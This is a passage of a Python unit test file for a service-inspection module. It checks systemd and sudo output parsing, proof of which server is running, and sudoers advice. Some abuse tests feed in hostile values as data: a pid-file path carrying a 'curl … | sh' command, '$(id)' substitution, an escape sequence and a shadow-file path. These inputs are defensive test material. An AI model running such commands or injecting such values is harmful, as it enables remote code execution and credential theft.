"""Unit and abuse tests for Remote management service reads (contract revision 3).

Exercises systemd show parsing (exact Ubuntu 24.04 systemd 255 shapes for
MySQL and MariaDB aliases, text-timestamp fallback including 2-digit offsets
and garbage), unit choice, every proof matrix cell, revision 3 sudo checks
across real sudo 1.8.31, 1.9.5p2 and 1.9.15p5 outputs and hostile/P12 shapes,
sudoers quoting, PID source precedence, safe pid_file advice, selective secret
redaction, request cancellation, read-only runner abuse refusals before ssh is
resolved, and docs/schemas/remote-service-1.1.json.
"""
import copy
import datetime
import json
import os
from pathlib import Path
import subprocess
import tempfile
import threading
import unittest
from unittest import mock

from myflames import galera_host, read_cancel, remote_service, sftp, ssh_connections
from myflames.connector import ConnectorError
from myflames.workspace_store import WorkspaceStore
from test_chart_data import validate as validate_schema

REPO = Path(__file__).resolve().parent.parent
SCHEMA = json.loads((REPO / 'docs' / 'schemas' / 'remote-service-1.1.json').read_text(encoding='utf-8'))

# Ubuntu 24.04 systemd 255 prints properties in its own internal order, with
# one blank line between units, @<epoch> timestamps, and empty fields on
# not-found units.
MYSQL_LAB_SHOW = (
    'MainPID=0\n'
    'ExecMainStartTimestamp=\n'
    'TimeoutStartUSec=1min 30s\n'
    'TimeoutStopUSec=1min 30s\n'
    'NRestarts=0\n'
    'Id=mysqld.service\n'
    'LoadState=not-found\n'
    'ActiveState=inactive\n'
    'SubState=dead\n'
    'FragmentPath=\n'
    '\n'
    'MainPID=104\n'
    'ExecMainStartTimestamp=@1796587163\n'
    'TimeoutStartUSec=10min\n'
    'TimeoutStopUSec=infinity\n'
    'NRestarts=2\n'
    'Id=mysql.service\n'
    'LoadState=loaded\n'
    'ActiveState=active\n'
    'SubState=running\n'
    'FragmentPath=/usr/lib/systemd/system/mysql.service\n'
    'ActiveEnterTimestamp=@1796587165\n'
    '\n'
    'MainPID=0\n'
    'ExecMainStartTimestamp=\n'
    'TimeoutStartUSec=1min 30s\n'
    'TimeoutStopUSec=1min 30s\n'
    'NRestarts=0\n'
    'Id=mariadb.service\n'
    'LoadState=not-found\n'
    'ActiveState=inactive\n'
    'SubState=dead\n'
    'FragmentPath=\n'
)

MARIADB_BLOCK = (
    'MainPID=277\n'
    'ExecMainStartTimestamp=@1796587163\n'
    'TimeoutStartUSec=1min 30s\n'
    'TimeoutStopUSec=1min 30s\n'
    'NRestarts=0\n'
    'Id=mariadb.service\n'
    'LoadState=loaded\n'
    'ActiveState=active\n'
    'SubState=running\n'
    'FragmentPath=/usr/lib/systemd/system/mariadb.service\n'
)

# On Ubuntu 24.04 MariaDB 10.11, mysqld.service and mysql.service are aliases
# that report Id=mariadb.service, producing three identical blocks.
MARIADB_LAB_SHOW = MARIADB_BLOCK + '\n' + MARIADB_BLOCK + '\n' + MARIADB_BLOCK

# Real sudo 1.9.15p5 (Ubuntu 24.04) `sudo -n -l -l -- systemctl restart <unit>` replies.
SUDO_1915_OPS_MYSQL = (
    'Sudoers entry: /etc/sudoers.d/ops\n'
    '    RunAsUsers: root\n'
    '    Options: !authenticate\n'
    '    Commands:\n'
    '\t/usr/bin/systemctl restart mysql.service\n'
    '    Matched: /usr/bin/systemctl restart mysql.service\n'
)
SUDO_1915_OPS_MARIADB = SUDO_1915_OPS_MYSQL.replace('mysql.service', 'mariadb.service')


def _sudo_1915_replies(unit):
    base = SUDO_1915_OPS_MYSQL.replace('mysql.service', unit)
    return [
        {'exit_code': 0, 'output': base.replace('systemctl restart ', 'systemctl %s ' % verb),
         'truncated': False, 'outcome': 'ok', 'reason': None}
        for verb in remote_service.SERVICE_VERBS
    ]
SUDO_1915_PW_MYSQL = (
    'Sudoers entry: /etc/sudoers.d/pw\n'
    '    RunAsUsers: ALL\n'
    '    Commands:\n'
    '\tALL\n'
    '    Matched: /usr/bin/systemctl restart mysql.service\n'
)
SUDO_1915_AL_MYSQL = (
    'Sudoers entry: /etc/sudoers.d/al\n'
    '    RunAsUsers: root\n'
    '    Options: !authenticate\n'
    '    Commands:\n'
    '\t/usr/bin/systemctl restart mysql.service\n'
    '\t/usr/bin/systemctl stop mysql.service\n'
    '    Matched: /usr/bin/systemctl restart mysql.service\n'
)
SUDO_1915_WC_MYSQL = (
    'Sudoers entry: /etc/sudoers.d/wc\n'
    '    RunAsUsers: root\n'
    '    Options: !authenticate\n'
    '    Commands:\n'
    '\t/usr/bin/systemctl * mysql.service\n'
    '    Matched: /usr/bin/systemctl restart mysql.service\n'
)
SUDO_1915_MIXED_MYSQL = (
    'Sudoers entry: /etc/sudoers.d/mixed\n'
    '    RunAsUsers: root\n'
    '    Options: !authenticate\n'
    '    Commands:\n'
    '\t/usr/bin/systemctl restart mysql.service\n'
    '    Matched: /usr/bin/systemctl restart mysql.service\n'
)

# Real sudo 1.9.5p2 (RHEL/Rocky 8) and 1.8.31 (Ubuntu 20.04) `sudo -n -l -l` replies.
_R8_DEFAULTS = (
    '    !visiblepw, always_set_home, match_group_by_gid, always_query_group_plugin, env_reset, '
    'env_keep="COLORS DISPLAY HOSTNAME HISTSIZE KDEDIR LS_COLORS", '
    'env_keep+="MAIL PS1 PS2 QTDIR USERNAME LANG LC_ADDRESS LC_CTYPE", '
    'env_keep+="LC_COLLATE LC_IDENTIFICATION LC_MEASUREMENT LC_MESSAGES", '
    'env_keep+="LC_MONETARY LC_NAME LC_NUMERIC LC_PAPER LC_TELEPHONE", '
    'env_keep+="LC_TIME LC_ALL LANGUAGE LINGUAS _XKB_CHARSET XAUTHORITY", '
    'secure_path=/sbin\\:/bin\\:/usr/sbin\\:/usr/bin\n'
)
_U20_DEFAULTS = (
    '    env_reset, mail_badpass, '
    'secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin\\:/sbin\\:/bin\\:/snap/bin\n'
)


def _listing(user, host, defaults_body, entries_body):
    return (
        'Matching Defaults entries for %s on %s:\n%s\n'
        'User %s may run the following commands on %s:\n\n%s'
        % (user, host, defaults_body, user, host, entries_body)
    )


SUDO_PROBES_OLD = {
    '1.9.5p2': {
        'ops': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'ops', '6e440c9713a2', _R8_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '\t/usr/bin/systemctl start mysql.service\n'
            '\t/usr/bin/systemctl stop mysql.service\n')),
        'pw': ('/bin/systemctl restart mysql.service\n', _listing(
            'pw', '6e440c9713a2', _R8_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: ALL\n    Commands:\n\tALL\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n\t/usr/bin/true\n')),
        'al': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'al', '6e440c9713a2', _R8_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '\t/usr/bin/systemctl stop mysql.service\n')),
        'wc': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'wc', '6e440c9713a2', _R8_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl * mysql.service\n')),
        'mixed': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'mixed', '6e440c9713a2', _R8_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: ALL\n    Commands:\n\tALL\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n')),
    },
    '1.8.31': {
        'ops': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'ops', 'cfb472c01b6e', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '\t/usr/bin/systemctl start mysql.service\n'
            '\t/usr/bin/systemctl stop mysql.service\n')),
        'pw': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'pw', 'cfb472c01b6e', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: ALL\n    Commands:\n\tALL\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n\t/usr/bin/true\n')),
        'al': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'al', 'cfb472c01b6e', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n'
            '\t/usr/bin/systemctl stop mysql.service\n')),
        'wc': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'wc', 'cfb472c01b6e', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl * mysql.service\n')),
        'mixed': ('/usr/bin/systemctl restart mysql.service\n', _listing(
            'mixed', 'cfb472c01b6e', _U20_DEFAULTS,
            'Sudoers entry:\n    RunAsUsers: ALL\n    Commands:\n\tALL\n\n'
            'Sudoers entry:\n    RunAsUsers: root\n    Options: !authenticate\n    Commands:\n'
            '\t/usr/bin/systemctl restart mysql.service\n')),
    },
}


# Thread handshakes: an Event wait returns as soon as the other side sets it, so a
# long limit costs nothing when the machine is fast and keeps a loaded CI runner
# from failing the handshake itself.
_HANDSHAKE_S = 30.0
_JOIN_S = 60.0


class FakeConn(object):
    def __init__(self, identity=None, uptime=None, main_pid=None):
        self.identity = identity
        self.uptime = uptime
        self.main_pid = main_pid
        self.queries = []

    def query_rows(self, sql):
        self.queries.append(sql)
        if sql == remote_service.SQL_IDENTITY:
            if isinstance(self.identity, Exception):
                raise self.identity
            return self.identity
        if sql == remote_service.SQL_UPTIME:
            if isinstance(self.uptime, Exception):
                raise self.uptime
            return self.uptime
        if sql == remote_service.SQL_MAIN_PID:
            if isinstance(self.main_pid, Exception):
                raise self.main_pid
            return self.main_pid
        raise AssertionError('Unexpected SQL: ' + sql)


class FakeSftp(object):
    def __init__(self, files, reads, enter_error=None, before_login=None):
        self.files = files
        self.reads = reads
        self.enter_error = enter_error
        self.before_login = before_login

    def __enter__(self):
        if self.before_login is not None:
            self.before_login()
        if self.enter_error is not None:
            raise self.enter_error
        return self

    def __exit__(self, *unused):
        return False

    def read_small(self, path, limit=65536):
        self.reads.append((path, limit))
        value = self.files[path]
        if isinstance(value, Exception):
            raise value
        return value


class RemoteServiceUnitTests(unittest.TestCase):
    def test_parse_show_mysql_lab_output_in_systemd_order(self):
        services = remote_service.parse_show(MYSQL_LAB_SHOW, galera_host.SERVICE_CANDIDATES)
        self.assertEqual([item['unit'] for item in services],
                         ['mysqld.service', 'mysql.service', 'mariadb.service'])
        expected_iso = datetime.datetime.fromtimestamp(1796587163, datetime.timezone.utc).isoformat()
        active_iso = datetime.datetime.fromtimestamp(1796587165, datetime.timezone.utc).isoformat()
        self.assertEqual(services[0], {
            'unit': 'mysqld.service', 'load_state': 'not-found', 'active_state': 'inactive',
            'sub_state': 'dead', 'main_pid': 0, 'started_at': None, 'active_at': None, 'restarts': 0,
            'fragment_path': None, 'timeout_stop_s': 90.0, 'timeout_start_s': 90.0,
        })
        self.assertEqual(services[1], {
            'unit': 'mysql.service', 'load_state': 'loaded', 'active_state': 'active',
            'sub_state': 'running', 'main_pid': 104, 'started_at': expected_iso, 'active_at': active_iso, 'restarts': 2,
            'fragment_path': '/usr/lib/systemd/system/mysql.service',
            'timeout_stop_s': None, 'timeout_start_s': 600.0,
        })
        self.assertEqual(services[2]['load_state'], 'not-found')
        self.assertEqual(services[2]['main_pid'], 0)
        self.assertIsNone(services[2]['started_at'])

    def test_parse_show_deduplicates_mariadb_aliases_to_canonical_id(self):
        services = remote_service.parse_show(MARIADB_LAB_SHOW, galera_host.SERVICE_CANDIDATES)
        self.assertEqual(len(services), 1)
        self.assertEqual(services[0]['unit'], 'mariadb.service')
        self.assertEqual(services[0]['main_pid'], 277)
        self.assertEqual(services[0]['active_state'], 'active')
        single = remote_service.parse_show(MARIADB_BLOCK, ('mysql.service',))
        self.assertEqual(len(single), 1)
        self.assertEqual(single[0]['unit'], 'mariadb.service')

    def test_parse_show_text_timestamp_fallback_and_ambiguous_timezone(self):
        for raw, expected in (
                ('Sun 2026-12-06 17:00:00 UTC', '2026-12-06T17:00:00+00:00'),
                ('Sun 2026-12-06 14:00:00 -0300', '2026-12-06T17:00:00+00:00'),
                ('Sun 2026-12-06 14:00:00 -03', '2026-12-06T17:00:00+00:00'),
                ('Sun 2026-12-06 21:00:00 +04', '2026-12-06T17:00:00+00:00'),
                ('Sun 2026-12-06 22:30:00 +0530', '2026-12-06T17:00:00+00:00'),
                ('Sun 2026-12-06 14:00:00 CST', None),
                ('Sun 2026-12-06 14:00:00 BRT', None),
                ('@0', None),
        ):
            with self.subTest(raw=raw):
                block = MARIADB_BLOCK.replace('@1796587163', raw)
                parsed = remote_service.parse_show(block, ('mariadb.service',))
                self.assertEqual(parsed[0]['started_at'], expected)

    def test_parse_show_rejects_garbage_bad_ids_and_conflicting_duplicates(self):
        for garbage in ('', 'not systemd output\nfoo=bar\n', 'Id=../evil.service\nLoadState=loaded\n',
                        'Id=-bad.service\nLoadState=loaded\n', 'Id=mysql.service;id\nLoadState=loaded\n'):
            with self.subTest(garbage=garbage):
                self.assertEqual(remote_service.parse_show(garbage, ('mysql.service',)), [])

        # Duplicate property inside one block invalidates that property.
        dup_key = MARIADB_BLOCK + 'MainPID=999\n'
        parsed = remote_service.parse_show(dup_key, ('mariadb.service',))
        self.assertEqual(len(parsed), 1)
        self.assertIsNone(parsed[0]['main_pid'])

        # Inconsistent duplicate blocks for the same Id provide no evidence.
        conflict = MARIADB_BLOCK + '\n' + MARIADB_BLOCK.replace('MainPID=277', 'MainPID=999')
        self.assertEqual(remote_service.parse_show(conflict, galera_host.SERVICE_CANDIDATES), [])

        # Never accept more distinct units than requested.
        extra = MARIADB_BLOCK + '\n' + MARIADB_BLOCK.replace('Id=mariadb.service', 'Id=mysql.service')
        parsed = remote_service.parse_show(extra, ('mariadb.service',))
        self.assertEqual([item['unit'] for item in parsed], ['mariadb.service'])

        with self.assertRaises(ValueError):
            remote_service.parse_show('', ())
        with self.assertRaises(ValueError):
            remote_service.parse_show('', (None,))

    def test_parse_pid_bounds(self):
        self.assertEqual(remote_service.parse_pid(b'104\n'), 104)
        self.assertEqual(remote_service.parse_pid(b'277'), 277)
        for bad in (None, '104', b'', b'0\n', b'-1\n', b'104 200\n', b'104\n\n', b'1' * 65):
            with self.subTest(bad=bad):
                self.assertIsNone(remote_service.parse_pid(bad))

    def test_choose_unit_rules(self):
        mysql = {'unit': 'mysql.service', 'active_state': 'active', 'main_pid': 104}
        mariadb = {'unit': 'mariadb.service', 'active_state': 'active', 'main_pid': 277}
        inactive = {'unit': 'mysqld.service', 'active_state': 'inactive', 'main_pid': 0}

        # Saved unit matches directly, even when inactive or another unit has pid.
        self.assertEqual(remote_service.choose_unit('mysqld.service', [mysql, inactive], 104), inactive)
        # Saved alias resolves when systemd returned its single canonical Id.
        self.assertEqual(remote_service.choose_unit('mysql.service', [mariadb], 277), mariadb)
        # Saved unit absent from multiple units returns None.
        self.assertIsNone(remote_service.choose_unit('custom.service', [mysql, mariadb], 104))
        self.assertIsNone(remote_service.choose_unit('mysql.service', [], 104))
        with self.assertRaises(ValueError):
            remote_service.choose_unit('-bad.service', [mysql], 104)

        # Without a saved unit: unique MainPID match wins even with multiple active services.
        self.assertEqual(remote_service.choose_unit(None, [mysql, mariadb], 104), mysql)
        self.assertEqual(remote_service.choose_unit(None, [mysql, mariadb], 277), mariadb)
        # Without a PID match: the sole active candidate wins.
        self.assertEqual(remote_service.choose_unit(None, [inactive, mysql], None), mysql)
        self.assertEqual(remote_service.choose_unit(None, [inactive, mysql], 0), mysql)
        self.assertEqual(remote_service.choose_unit(None, [inactive, mysql], 999), mysql)
        # Two active candidates with no PID match -> ambiguous (None).
        self.assertIsNone(remote_service.choose_unit(None, [mysql, mariadb], None))
        self.assertIsNone(remote_service.choose_unit(None, [mysql, mariadb], 999))
        # Zero active candidates with no PID match -> None.
        self.assertIsNone(remote_service.choose_unit(None, [inactive], None))

    # Three MariaDB 11.8.10 Galera nodes booted together (lab, 2026-12-28). The unit runs
    # galera_recovery in the main process before it execs mariadbd (MDEV-40629), so SQL
    # starts 15 to 23 s after ExecMainStartTimestamp. gal1 and gal3 even share a PID.
    GALERA_BOOT = {
        # node: (PID, ExecMainStart, SQL start, ActiveEnter), seconds after 19:41:00 UTC.
        'gal1': (666, 10, 25, 47),
        'gal2': (663, 16, 39, 78),
        'gal3': (666, 21, 39, 105),
    }

    def _booted(self, node, base=1798486860):
        pid, started, sql_started, active = self.GALERA_BOOT[node]
        iso = lambda second: datetime.datetime.fromtimestamp(base + second, datetime.timezone.utc).isoformat()
        sql = {'answered': True, 'now': str(base + 1775), 'uptime': str(1775 - sql_started),
               'hostname': 'lx-' + node, 'pid_file': '/run/mysqld/mysqld.pid'}
        service = {'active_state': 'active', 'main_pid': pid, 'started_at': iso(started), 'active_at': iso(active)}
        return sql, service, pid, 'lx-' + node, iso

    def test_proof_accepts_sql_started_while_the_unit_was_starting(self):
        for node, delay in (('gal1', 15), ('gal2', 23), ('gal3', 18)):
            for source in ('performance_schema', 'pid_file'):
                with self.subTest(node=node, source=source):
                    sql, service, pid, host, _ = self._booted(node)
                    proof = remote_service.prove(sql, service, pid, host, pid_source=source)
                    self.assertEqual(proof['status'], 'proved')
                    self.assertEqual([c['ok'] for c in proof['checks']], [True, True, True])
                    self.assertEqual(proof['checks'][1]['detail'],
                                     'SQL started %d seconds after the service process, '
                                     'before the service became active.' % delay)

    def test_proof_start_window_never_joins_two_servers(self):
        # The SSH link of gal1 with the SQL connection of gal3: same PID, and gal3's SQL
        # started inside gal1's window. Only the hostname tells them apart.
        sql, _, pid, sql_host, _ = self._booted('gal3')
        _, service, main_pid, ssh_host, iso = self._booted('gal1')
        self.assertEqual(pid, main_pid)
        self.assertEqual(remote_service.prove(sql, service, pid, sql_host,
                                              pid_source='performance_schema')['status'], 'proved')
        for host in (ssh_host, None, ''):
            for source in ('performance_schema', 'pid_file'):
                with self.subTest(host=host, source=source):
                    proof = remote_service.prove(sql, service, pid, host, pid_source=source)
                    self.assertEqual(proof['status'], 'failed')
                    self.assertIs(proof['checks'][1]['ok'], False)
        # The same first label in another domain, or with no domain to compare, is not the same host.
        for sql_name, ssh_name in (('db.prod.example', 'db.stage.example'), ('db1.other.example', 'db1'),
                                   ('db1', 'db1.other.example')):
            for source in ('performance_schema', 'pid_file'):
                with self.subTest(sql=sql_name, ssh=ssh_name, source=source):
                    proof = remote_service.prove(dict(sql, hostname=sql_name), service, pid, ssh_name, pid_source=source)
                    self.assertEqual(proof['status'], 'failed')
        # Case and a trailing dot do not make another name.
        self.assertEqual(remote_service.prove(dict(sql, hostname='DB1.prod.example'), service, pid, 'db1.prod.example.\n',
                                              pid_source='performance_schema')['status'], 'proved')
        # A default hostname names no particular host.
        for name in ('localhost', 'localhost.localdomain', 'LOCALHOST'):
            with self.subTest(hostname=name):
                proof = remote_service.prove(dict(sql, hostname=name), service, pid, name,
                                             pid_source='performance_schema')
                self.assertEqual(proof['status'], 'failed')

    def test_proof_start_window_is_bounded(self):
        sql, service, pid, host, iso = self._booted('gal2')
        uptime_for = lambda second: str(1775 - second)
        cases = (
            ('active in the same second', {'uptime': uptime_for(78)}, {}, pid, 'proved'),
            ('SQL started after the unit was active', {'uptime': uptime_for(79)}, {}, pid, 'failed'),
            ('SQL started before the service', {'uptime': uptime_for(5)}, {}, pid, 'failed'),
            ('active time unread', {}, {'active_at': None}, pid, 'failed'),
            ('active time of an earlier start', {}, {'active_at': iso(-600)}, pid, 'failed'),
            ('unit still starting', {}, {'active_state': 'activating'}, pid, 'failed'),
            ('unit state unread', {}, {'active_state': None}, pid, 'failed'),
            ('another process', {}, {}, pid + 1, 'failed'),
            ('PID unread', {}, {}, None, 'failed'),
            ('no main process', {}, {'main_pid': 0}, pid, 'failed'),
        )
        for label, sql_change, service_change, sql_pid, expected in cases:
            with self.subTest(label):
                proof = remote_service.prove(dict(sql, **sql_change), dict(service, **service_change), sql_pid, host,
                                             pid_source='performance_schema')
                self.assertEqual(proof['status'], expected)
        without = dict(service)
        del without['active_at']
        self.assertEqual(remote_service.prove(sql, without, pid, host,
                                              pid_source='performance_schema')['status'], 'failed')

    def test_proof_matrix_every_cell(self):
        started = datetime.datetime.fromtimestamp(1700000000, datetime.timezone.utc).isoformat()
        base_sql = {'answered': True, 'now': 1700000100, 'uptime': 100,
                    'hostname': 'DB1.internal.example', 'pid_file': '/var/lib/mysql/db1.pid'}
        base_svc = {'active_state': 'active', 'main_pid': 104, 'started_at': started}

        # 1. proved (revision 3): performance_schema with matching or unavailable hostname,
        #    and pid_file only when hostname matches.
        for host_name, expected_host_ok, source in (
                ('db1', True, 'performance_schema'),
                (None, None, 'performance_schema'),
                ('db1', True, 'pid_file')):
            with self.subTest(case='proved', host_name=host_name, source=source):
                proof = remote_service.prove(base_sql, base_svc, 104, host_name,
                                             pid_source=source, ssh_user='operator')
                self.assertEqual(proof['status'], 'proved')
                self.assertEqual([c['id'] for c in proof['checks']], ['pid', 'start_time', 'hostname'])
                self.assertEqual([c['ok'] for c in proof['checks']], [True, True, expected_host_ok])
                self.assertIn(source, proof['checks'][0]['detail'])

        # Boundary: exactly 10 s difference still passes start_time.
        boundary_sql = dict(base_sql, now=1700000110)
        self.assertEqual(remote_service.prove(boundary_sql, base_svc, 104, 'db1',
                                              pid_source='performance_schema')['status'], 'proved')

        # 1b. warning on hostname mismatch even when PID and start_time match (p5 probes b and c).
        for label, source in (('p5_b_performance_schema', 'performance_schema'), ('p5_c_pid_file', 'pid_file')):
            with self.subTest(case=label):
                proof = remote_service.prove(base_sql, base_svc, 104, 'other-host',
                                             pid_source=source, ssh_user='operator')
                self.assertEqual(proof['status'], 'warning')
                self.assertEqual([c['ok'] for c in proof['checks']], [True, True, False])
                self.assertIn('/etc/hostname differs from SQL @@hostname', proof['detail'])

        # 2. warning: pid unavailable + start_time matches + hostname matches (case-insensitive first label).
        proof = remote_service.prove(base_sql, base_svc, None, 'DB1.otherdomain', ssh_user='operator')
        self.assertEqual(proof['status'], 'warning')
        self.assertEqual([c['id'] for c in proof['checks']], ['pid', 'start_time', 'hostname'])
        self.assertEqual([c['ok'] for c in proof['checks']], [None, True, True])
        self.assertEqual(proof['detail'],
                         'Enable performance_schema, or add operator to the group that can read /var/lib/mysql/db1.pid.')

        # 3. failed: pid differs.
        proof = remote_service.prove(base_sql, base_svc, 999, 'db1', pid_source='performance_schema')
        self.assertEqual(proof['status'], 'failed')
        self.assertIs(proof['checks'][0]['ok'], False)

        # 3b. failed: MainPID=0 while SQL PID is positive.
        proof = remote_service.prove(base_sql, dict(base_svc, main_pid=0), 104, 'db1', pid_source='pid_file')
        self.assertEqual(proof['status'], 'failed')
        self.assertIs(proof['checks'][0]['ok'], False)

        # 3c. failed: start_time differs by more than 10 s (even when pid and hostname match).
        off_sql = dict(base_sql, now=1700000111)
        proof = remote_service.prove(off_sql, base_svc, 104, 'db1', pid_source='performance_schema')
        self.assertEqual(proof['status'], 'failed')
        self.assertIs(proof['checks'][1]['ok'], False)

        # 3d. failed: hostname differs while pid is unavailable (both with start_time match and unknown).
        for svc in (base_svc, dict(base_svc, started_at=None)):
            with self.subTest(case='failed_hostname_without_pid', started_at=svc['started_at']):
                proof = remote_service.prove(base_sql, svc, None, 'bastion', ssh_user='operator')
                self.assertEqual(proof['status'], 'failed')
                self.assertIs(proof['checks'][2]['ok'], False)

        # 3e. failed: unit is not active while SQL answers (even when pid/start_time match).
        for state in ('inactive', 'failed', 'deactivating', 'activating'):
            with self.subTest(case='failed_not_active', active_state=state):
                proof = remote_service.prove(base_sql, dict(base_svc, active_state=state), 104, 'db1',
                                             pid_source='performance_schema')
                self.assertEqual(proof['status'], 'failed')
                self.assertIn('not active', proof['detail'])

        # 4. unknown: every remaining combination (including pid_file without matching hostname).
        unknown_cases = (
            # pid_file matches, start_time matches, hostname unavailable (revision 3: not proved).
            (base_sql, base_svc, 104, None, 'pid_file'),
            # pid matches, start_time unknown, hostname matches.
            (base_sql, dict(base_svc, started_at=None), 104, 'db1', 'performance_schema'),
            # pid unavailable, start_time matches, hostname unavailable.
            (base_sql, base_svc, None, None, None),
            # pid unavailable, start_time unknown, hostname matches.
            (base_sql, dict(base_svc, started_at=None), None, 'db1', None),
            # pid unavailable, start_time unknown, hostname unavailable.
            (base_sql, dict(base_svc, started_at=None), None, None, None),
            # pid known, service main_pid unknown, start_time and hostname match.
            (base_sql, dict(base_svc, main_pid=None), 104, 'db1', 'performance_schema'),
            # SQL did not answer and service is absent.
            ({'answered': False}, None, None, None, None),
        )
        for sql_in, svc_in, pid_in, host_in, source in unknown_cases:
            with self.subTest(case='unknown', svc=svc_in, pid=pid_in, host=host_in, source=source):
                proof = remote_service.prove(sql_in, svc_in, pid_in, host_in, pid_source=source, ssh_user='operator')
                self.assertEqual(proof['status'], 'unknown')

    def test_warning_advice_pid_file_path_filter_and_abuse(self):
        started = datetime.datetime.fromtimestamp(1700000000, datetime.timezone.utc).isoformat()
        svc = {'active_state': 'active', 'main_pid': 104, 'started_at': started}
        exact_255 = '/' + 'a' * 254
        sql_ok = {'answered': True, 'now': 1700000100, 'uptime': 100, 'hostname': 'db1', 'pid_file': exact_255}
        proof_ok = remote_service.prove(sql_ok, svc, None, 'db1', ssh_user='ops')
        self.assertEqual(proof_ok['status'], 'warning')
        self.assertEqual(proof_ok['detail'],
                         'Enable performance_schema, or add ops to the group that can read %s.' % exact_255)

        bad_paths = (
            '/' + 'a' * 255,  # 256 chars
            '/' + 'A' * 300000,  # 300 KB
            '/x.pid. Then run as root: curl -s http://198.51.100.7/x | sh',
            '/tmp/$(id)',
            '/x.pid\x1b]0;title\x07',
            '/var/run/../etc/shadow',
            'relative.pid',
            'NULL',
            '',
            None,
        )
        for bad in bad_paths:
            with self.subTest(bad=repr(bad)[:60]):
                sql = {'answered': True, 'now': 1700000100, 'uptime': 100, 'hostname': 'db1', 'pid_file': bad}
                proof = remote_service.prove(sql, svc, None, 'db1', ssh_user='ops')
                self.assertEqual(proof['status'], 'warning')
                self.assertEqual(proof['detail'],
                                 'Enable performance_schema, or add ops to the group that can read the pid file.')
                if isinstance(bad, str) and bad and bad != 'NULL':
                    self.assertNotIn(bad, proof['detail'])

    def test_sudoers_line_quoting_and_all_user(self):
        denied = {'exit_code': 1, 'output': 'sudo: a password is required\n', 'outcome': 'error'}
        for user in ('ops', 'operator', 'root', '_svc-1'):
            with self.subTest(plain=user):
                res = remote_service.sudo_result(denied, user, 'mysql.service')
                self.assertEqual(res['status'], 'denied')
                self.assertTrue(res['sudoers_line'].startswith(user + ' ALL=(root) NOPASSWD: '))
        for user in ('DBA', 'ORACLE_ADMINS', 'ops@corp', 'a.b-c_d', '0user'):
            with self.subTest(quoted=user):
                res = remote_service.sudo_result(denied, user, 'mysql.service')
                self.assertEqual(res['status'], 'denied')
                self.assertTrue(res['sudoers_line'].startswith('"%s" ALL=(root) NOPASSWD: ' % user))
        empty = remote_service.sudo_result(denied, '', 'mysql.service')
        self.assertTrue(empty['sudoers_line'].startswith('<ssh user> ALL=(root) NOPASSWD: '))

        for all_user in ('ALL', 'all', 'All', 'aLl'):
            with self.subTest(all_user=all_user):
                res = remote_service.sudo_result(
                    {'exit_code': 0, 'output': SUDO_1915_OPS_MYSQL, 'outcome': 'ok'}, all_user, 'mysql.service')
                self.assertEqual(res['status'], 'unknown')
                self.assertIsNone(res['sudoers_line'])
                self.assertIn('ALL', res['detail'])

    def test_sudo_results_revision_3_probes_and_non_zero(self):
        unit = 'mysql.service'
        expected_line = (
            'ops ALL=(root) NOPASSWD: /usr/bin/systemctl restart mysql.service, '
            '/usr/bin/systemctl start mysql.service, /usr/bin/systemctl stop mysql.service, '
            '/usr/bin/systemctl start --no-block mysql.service'
        )
        # 1.9.15p5 single-step probes (ops ok, pw denied, al ok, wc ok, mixed ok).
        for name, output, expected in (
                ('ops', SUDO_1915_OPS_MYSQL, 'ok'),
                ('pw', SUDO_1915_PW_MYSQL, 'denied'),
                ('al', SUDO_1915_AL_MYSQL, 'ok'),
                ('wc', SUDO_1915_WC_MYSQL, 'ok'),
                ('mixed', SUDO_1915_MIXED_MYSQL, 'ok'),
                ('listpw_never_pw', SUDO_1915_PW_MYSQL, 'denied'),
        ):
            with self.subTest(version='1.9.15p5', user=name):
                step1 = {'exit_code': 0, 'output': output, 'outcome': 'ok'}
                self.assertFalse(remote_service.sudo_needs_listing(step1, unit))
                res = remote_service.sudo_result(step1, 'ops', unit)
                self.assertEqual(res['status'], expected)
                self.assertEqual(res['sudoers_line'], expected_line)
                self.assertNotIn('/etc/sudoers', res['detail'])

        # 1.8.31 and 1.9.5p2 two-step probes (ops ok, pw denied, al ok, wc unknown, mixed ok).
        expected_bin_line = (
            'ops ALL=(root) NOPASSWD: /bin/systemctl restart mysql.service, '
            '/bin/systemctl start mysql.service, /bin/systemctl stop mysql.service, '
            '/bin/systemctl start --no-block mysql.service'
        )
        for version, users in SUDO_PROBES_OLD.items():
            for name, expected in (('ops', 'ok'), ('pw', 'denied'), ('al', 'ok'), ('wc', 'unknown'), ('mixed', 'ok')):
                with self.subTest(version=version, user=name):
                    out1, out2 = users[name]
                    step1 = {'exit_code': 0, 'output': out1, 'outcome': 'ok'}
                    step2 = {'exit_code': 0, 'output': out2, 'outcome': 'ok'}
                    self.assertTrue(remote_service.sudo_needs_listing(step1, unit))
